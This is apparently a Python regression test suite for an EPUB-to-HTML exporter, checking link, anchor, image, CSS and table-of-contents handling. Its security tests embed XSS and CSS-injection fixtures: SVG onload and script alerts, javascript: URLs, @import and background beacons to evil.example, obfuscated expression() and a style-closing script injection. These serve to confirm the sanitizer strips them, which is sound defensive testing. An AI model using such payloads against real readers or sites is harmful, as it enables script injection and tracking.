#!/usr/bin/env python3
"""Regression tests for tools/render_html.py (compatibility review H01-H16).

Builds minimal EPUBs in memory, runs the exporter, and asserts the observable
behaviour demanded by the review. Standard library only.

Usage: python3 tools/test_render_html.py
"""
from __future__ import annotations

import io
import sys
import zipfile
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import render_html as R  # noqa: E402

MIMETYPE = b"application/epub+zip"
CONTAINER = """<?xml version="1.0"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
 <rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles>
</container>"""


def opf(items: str, spine: str, extras: str = "") -> str:
    return f"""<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="uid">
 <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:identifier id="uid">urn:test:1</dc:identifier>
  <dc:title>测试书</dc:title>{extras}
 </metadata>
 <manifest>
  <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
  {items}
 </manifest>
 <spine {spine}>
  <itemref idref="c1"/><itemref idref="c2"/>
 </spine>
</package>"""


NAV = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops">
<body><nav epub:type="toc"><ol>
 <li><a href="c1.xhtml">第一章</a></li>
 <li><a href="c2.xhtml">第二章</a></li>
</ol></nav></body></html>"""


def make_epub(files: dict[str, bytes | str]) -> Path:
    fd, name = tempfile.mkstemp(suffix=".epub")
    import os
    os.close(fd)
    with zipfile.ZipFile(name, "w") as z:
        zi = zipfile.ZipInfo("mimetype")
        zi.compress_type = zipfile.ZIP_STORED
        z.writestr(zi, MIMETYPE)
        z.writestr("META-INF/container.xml", CONTAINER)
        for path, data in files.items():
            z.writestr(path, data.encode("utf-8") if isinstance(data, str) else data)
    return Path(name)


def book(ch1: str, ch2: str = "<html><body><p>二</p></body></html>", nav: str = NAV) -> Path:
    items = ('<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
             '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>')
    return make_epub({
        "OEBPS/content.opf": opf(items, ""),
        "OEBPS/nav.xhtml": nav,
        "OEBPS/c1.xhtml": ch1,
        "OEBPS/c2.xhtml": ch2,
    })


def export(p: Path) -> dict:
    return R.parse_epub(p)


def html_of(info: dict, i: int = 0) -> str:
    return info["chapters"][i]["html"]


RESULTS: list[tuple[str, bool, str]] = []


def check(code: str, cond: bool, msg: str = "") -> None:
    RESULTS.append((code, bool(cond), msg))


XHTML = 'xmlns="http://www.w3.org/1999/xhtml"'

# H01: 同章锚点与跨章链接
info = export(book(
    f'<html {XHTML}><body><p id="top">一</p><a href="c1.xhtml#top">同章锚点</a>'
    f'<a href="c2.xhtml">去二章</a></body></html>'))
h = html_of(info)
check("H01", 'data-ch="0"' in h and 'data-ch="1"' in h and 'data-frag="top"' in h,
      f"same-book+next-chapter links: {h}")

# H02: CDATA 正文
info = export(book(
    f'<html {XHTML}><body><p><![CDATA[CDATA 正文内容]]></p></body></html>'))
check("H02", "CDATA 正文内容" in html_of(info), f"CDATA text: {html_of(info)}")

# H03: 内部一般实体
info = export(book(
    f'<!DOCTYPE html [<!ENTITY words "实体展开的文字">]><html {XHTML}><body>'
    f'<p>&words;</p></body></html>'))
check("H03", "实体展开的文字" in html_of(info) and "&words;" not in html_of(info),
      f"general entity: {html_of(info)}")

# H04: aria-hidden 可见内容保留
info = export(book(
    f'<html {XHTML}><body><p aria-hidden="true">可见但辅助隐藏</p></body></html>'))
h = html_of(info)
check("H04", "可见但辅助隐藏" in h and 'aria-hidden="true"' in h, f"aria-hidden: {h}")

# H05: ol reversed
info = export(book(
    f'<html {XHTML}><body><ol reversed="reversed" start="5"><li>甲</li><li>乙</li></ol></body></html>'))
h = html_of(info)
check("H05", "reversed" in h and 'start="5"' in h, f"ol reversed: {h}")

# H06: pre 内联树 + 隐藏后代
info = export(book(
    f'<html {XHTML}><body><pre>甲<span id="inside" hidden="hidden">隐藏</span>乙'
    f'<code id="ci">码</code></pre></body></html>'))
h = html_of(info)
check("H06", "隐藏" not in h and 'id="ci"' in h and "甲" in h and "乙" in h,
      f"pre tree: {h}")

# H07: data: 图片
png_data = ("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAF"
            "AAH/q842iQAAAABJRU5ErkJggg==")
info = export(book(
    f'<html {XHTML}><body><p><img alt="点" src="data:image/png;base64,{png_data}"/></p></body></html>'))
h = html_of(info)
check("H07", "data:image/png" in h and "missing-image" not in h, f"data image: {h[:200]}")

# H08: 内联 SVG 引用归档图片
# 需要先造带图片的 epub
img_epub = make_epub({
    "OEBPS/content.opf": opf(
        '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
        '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>'
        '<item id="pic" href="pic.png" media-type="image/png"/>', ""),
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.xhtml": (f'<html {XHTML}><body><svg xmlns="http://www.w3.org/2000/svg" '
                       f'width="20" height="20"><image href="pic.png" width="20" height="20"/>'
                       f'</svg></body></html>'),
    "OEBPS/c2.xhtml": "<html><body><p>二</p></body></html>",
    "OEBPS/pic.png": bytes.fromhex("89504e470d0a1a0a"),
})
info = export(img_epub)
h = html_of(info)
check("H08", "data:" in h and 'href="pic.png"' not in h, f"svg image ref: {h[:200]}")

# H09: base href（图片放到 sub/ 下；链接指向 sub/ 里的后续章）
_h09 = make_epub({
    "OEBPS/content.opf": opf(
        '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
        '<item id="c2" href="sub/c2.xhtml" media-type="application/xhtml+xml"/>', ""),
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.xhtml": (f'<html {XHTML}><head><base href="sub/"/></head><body>'
                       f'<p><img alt="图" src="p.png"/></p><a href="c2.xhtml">链接</a></body></html>'),
    "OEBPS/sub/c2.xhtml": "<html><body><p>二</p></body></html>",
    "OEBPS/sub/p.png": bytes.fromhex("89504e470d0a1a0a"),
})
info = export(_h09)
h = html_of(info)
check("H09", "data:image/png" in h and 'data-ch="1"' in h, f"base href: {h}")

# H10: 目录图文混排标签
nav_img = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops">
<body><nav epub:type="toc"><ol>
 <li><a href="c1.xhtml">图文<img alt="混排"/>目录</a></li>
</ol></nav></body></html>"""
info = export(book(f'<html {XHTML}><body><p>一</p></body></html>', nav=nav_img))
titles = [t["title"] for t in info["toc"]]
check("H10", any("混排" in t for t in titles), f"nav label: {titles}")

# H11: 语义属性
info = export(book(
    f'<html {XHTML}><body><p><abbr title="世界卫生组织">WHO</abbr> '
    f'<time datetime="2026-12-01">今天</time> '
    f'<span aria-label="注意">!</span></p></body></html>'))
h = html_of(info)
check("H11", 'title="世界卫生组织"' in h and 'datetime="2026-12-01"' in h
      and 'aria-label="注意"' in h, f"semantic attrs: {h}")

# H12: body 锚点 ID + 锚点查询范围
info = export(book(f'<html {XHTML}><body id="chapter-start"><p>一</p></body></html>'))
h = html_of(info)
check("H12", 'id="chapter-start"' in h, f"body id: {h}")

# H13: SVG 主动内容清洗
info = export(book(
    f'<html {XHTML}><body><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">'
    f'<script>alert(2)</script><circle r="1" onclick="alert(3)"/></svg></body></html>'))
h = html_of(info)
check("H13", "onload" not in h and "onclick" not in h and "<script" not in h
      and "<circle" in h, f"svg sanitize: {h}")

# H14: display:none;display:block 级联
info = export(book(
    f'<html {XHTML}><body><p style="display:none;display:block">最终可见</p></body></html>'))
check("H14", "最终可见" in html_of(info), f"css cascade: {html_of(info)}")

# H15: 空 alt 装饰图（用合法 data: 图保证进入 <img> 分支）
info = export(book(
    f'<html {XHTML}><body><p><img alt="" src="data:image/png;base64,{png_data}"/></p></body></html>'))
h = html_of(info)
check("H15", '<img alt="" ' in h, f"empty alt: {h}")

# H16: 标题含 __CHAPTERS__ —— 用唯一标题构造
_h16_opf = opf(
    '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
    '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>', "",
).replace("<dc:title>测试书</dc:title>", "<dc:title>__CHAPTERS__ 字样</dc:title>")
heavy = make_epub({
    "OEBPS/content.opf": _h16_opf,
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.xhtml": f'<html {XHTML}><body><p>一</p></body></html>',
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
})
with tempfile.TemporaryDirectory() as td:
    out = Path(td) / "out.html"
    R.render(heavy, out)
    doc = out.read_text(encoding="utf-8")
check("H16", "var chapters = " in doc and "<title>__CHAPTERS__ 字样</title>" in doc,
      f"template once: title kept, placeholder replaced once")


# EXP-02: OPF 命名空间过滤与 meta refines 保留
_refines_opf = opf(
    '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
    '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>', "",
    '<meta refines="#c1" property="role" scheme="marc:relators">aut</meta>'
    '<x:title xmlns:x="urn:foreign">外来标题</x:title>')
info = export(make_epub({
    "OEBPS/content.opf": _refines_opf,
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.xhtml": f'<html {XHTML}><body><p>一</p></body></html>',
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
}))
check("EXP-02", info["title"] == "测试书", f"外来 dc:title 不得污染标题: {info['title']}")
check("EXP-02", any(r["property"] == "role" and r["value"] == "aut"
                    for r in info["refines"]), f"meta refines: {info['refines']}")

# EXP-02: linear="no" 不进入主翻页序列
_linear_opf = opf(
    '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
    '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>', "",
).replace('<itemref idref="c2"/>', '<itemref idref="c2" linear="no"/>')
info = export(make_epub({
    "OEBPS/content.opf": _linear_opf,
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.xhtml": f'<html {XHTML}><body><p>一</p></body></html>',
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
}))
check("EXP-02", len(info["chapters"]) == 1, f"linear=no 不应成为主章节: {len(info['chapters'])}")

# EXP-02: 独立 SVG 章节内联 DOM，内部文字与锚点保留
_svg_opf = opf(
    '<item id="c1" href="c1.svg" media-type="image/svg+xml"/>'
    '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>', "",
).replace('<itemref idref="c2"/>', '')
info = export(make_epub({
    "OEBPS/content.opf": _svg_opf,
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.svg": '<svg xmlns="http://www.w3.org/2000/svg"><text id="svg-label">矢量文字</text></svg>',
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
}))
h = html_of(info)
check("EXP-02", "<svg" in h and "矢量文字" in h and 'id="svg-label"' in h,
      f"SVG 章节内联: {h}")

# EXP-02: .css 样式表与章节内 <style> 都保留
_css_opf = opf(
    '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
    '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>'
    '<item id="css" href="book.css" media-type="text/css"/>', "",
)
_css_book = make_epub({
    "OEBPS/content.opf": _css_opf,
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/book.css": "p{color:#123456}",
    "OEBPS/c1.xhtml": f'<html {XHTML}><head><style>p{{font-weight:700}}</style></head><body><p>一</p></body></html>',
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
})
with tempfile.TemporaryDirectory() as td:
    _out = Path(td) / "out.html"
    R.render(_css_book, _out)
    _doc = _out.read_text(encoding="utf-8")
check("EXP-02", "#123456" in _doc and "font-weight:700" in _doc,
      "CSS 样式表与内联 style 均保留")

# EXP-02/SEC：书内 CSS 的白名单清洗。EXP-01 曾因 SVG <style> 可外发信息、
# 隐藏外壳 UI 而拦截；放行正文 CSS 后同类攻击面必须继续封住。
_evil_css = (
    "@import url(https://evil.example/x.css);\n"
    "body{background:url(https://evil.example/beacon?t=1)}\n"
    "#reader{display:none}\n#meta .t{visibility:hidden}\n"
    "p{-moz-binding:url(https://evil/b.xml);behavior:url(b.htc);"
    "width:expression(alert(1));color:blue}\n"
    r"p{w\69 dth:expr\65 ssion(alert(1))}" "\n"
    "p{exp/**/ression:1;color:red}\n"
    "@media(max-width:600px){p{color:#123456!important}}\n"
    "@font-face{font-family:x;src:url(data:font/woff2;base64,AAAA)}\n"
    "p{font-weight:700}\n"
    'p::after{content:"</style><script>alert(1)</script>"}'
)
_evil_book = make_epub({
    "OEBPS/content.opf": _css_opf,
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/book.css": _evil_css,
    "OEBPS/c1.xhtml": (
        f'<html {XHTML}><head><style>body{{display:none}}</style></head>'
        f'<body><p>正文</p></body></html>'
    ),
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
})
with tempfile.TemporaryDirectory() as td:
    _out = Path(td) / "out.html"
    R.render(_evil_book, _out)
    _doc = _out.read_text(encoding="utf-8")
_body_start = _doc.find("书籍自带样式表")
_book_part = _doc[_body_start:] if _body_start >= 0 else ""
for _bad in ("@import", "evil.example", "-moz-binding", "behavior:",
             "expression(", "expr\\65", "#reader{", "#meta .t",
             "body{display:none}"):
    check("SEC-CSS", _bad not in _book_part, f"危险 CSS 不得进入导出物: {_bad}")
for _good in ("#123456", "font-weight:700", "@media", "@font-face"):
    check("SEC-CSS", _good in _book_part, f"合法排版 CSS 必须保留: {_good}")
check("SEC-CSS", "\\3c " in _doc and "</style><script>" not in _doc,
      "尖括号必须转义，CSS 不能闭合 style 标签")


# EXP-02 回归：空 href 的 <a> 指向基址文档自身；分组 <span> 没有目标。
_nav_empty = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops">
<body><nav epub:type="toc"><ol>
 <li><a href="">空链接</a></li>
 <li><span>分组</span><ol><li><a href="c1.xhtml">第一章</a></li></ol></li>
</ol></nav></body></html>"""
info = export(book(
    f'<html {XHTML}><body><p>一</p></body></html>', nav=_nav_empty))
_by_title = {t["title"]: t for t in info["toc"]}
check("EXP-02-NAV", _by_title.get("空链接", {}).get("path") == "OEBPS/nav.xhtml",
      f"空 href 指向基址文档: {_by_title.get('空链接')}")
check("EXP-02-NAV", _by_title.get("分组", {}).get("path") == "",
      f"分组 span 目标为空: {_by_title.get('分组')}")

# SEC：内核门面返回的 HTML 必须经导出器同一套 sanitizer，不得直通 script/事件/危险 URL。
_mal = (
    '<p onclick="alert(1)" style="color:red">安全正文'
    '<a href="javascript:alert(1)">bad</a>'
    '<img src="javascript:alert(1)" onerror="alert(2)" alt="图">'
    '<svg onload="alert(3)"><script>alert(4)</script>'
    '<foreignObject><p>x</p></foreignObject>'
    '<image href="javascript:alert(5)"/></svg></p>'
    '<script>alert(6)</script><style>body{display:none}</style>'
)
_report = {
    "metadata": {"title": "X", "authors": [], "book_key": "k"},
    "toc": {"source": "nav", "entries": [
        {"level": 0, "label": "C", "path": "OEBPS/c1.xhtml", "fragment": ""},
    ]},
    "chapters": [{
        "chapter_index": 0, "chapter_path": "OEBPS/c1.xhtml", "title": "C",
        "html": _mal, "lang": "", "dir": "", "page_count": 1, "anchors": [],
        "chapter_css": "p{color:#123456;font-weight:700} body{display:none} @import url(evil.css);",
    }],
    "css": [], "warnings": {"epub": [], "toc": []},
}
_kp = make_epub({
    "OEBPS/content.opf": opf(
        '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>'
        '<item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>', ""),
    "OEBPS/nav.xhtml": NAV,
    "OEBPS/c1.xhtml": f'<html {XHTML}><body><p>安全正文</p></body></html>',
    "OEBPS/c2.xhtml": f'<html {XHTML}><body><p>二</p></body></html>',
})
_orig_kr = R.kernel_report
R.kernel_report = lambda _p: _report
try:
    info = R.parse_epub_kernel(_kp)
finally:
    R.kernel_report = _orig_kr
h = html_of(info)
for _bad in ("<script", "javascript:", "onclick", "onerror", "onload",
             "foreignObject", "<foreignobject", "display:none"):
    check("SEC-KERNEL", _bad not in h, f"内核 HTML 清洗后不得含 {_bad}: {h[:200]}")
check("SEC-KERNEL", "安全正文" in h and "bad" in h,
      f"清洗后正文保留: {h[:200]}")
_kbook_css = info.get("book_css", "")
check("SEC-KERNEL", "font-weight:700" in _kbook_css and "#123456" in _kbook_css,
      "章节内 style 经 sanitize_css 后保留排版语义: " + _kbook_css[:160])
check("SEC-KERNEL",
      "@import" not in _kbook_css and "body{display:none}" not in _kbook_css,
      "章节内 style 的 @import / 外壳隐藏声明被 sanitize_css 剥离: " + _kbook_css[:160])


if __name__ == "__main__":
    ok = 0
    for code, passed, msg in RESULTS:
        flag = "PASS" if passed else "FAIL"
        if passed:
            ok += 1
        print(f"[{flag}] {code} {msg}")
    print(f"\n{ok}/{len(RESULTS)} passed")
    sys.exit(0 if ok == len(RESULTS) else 1)
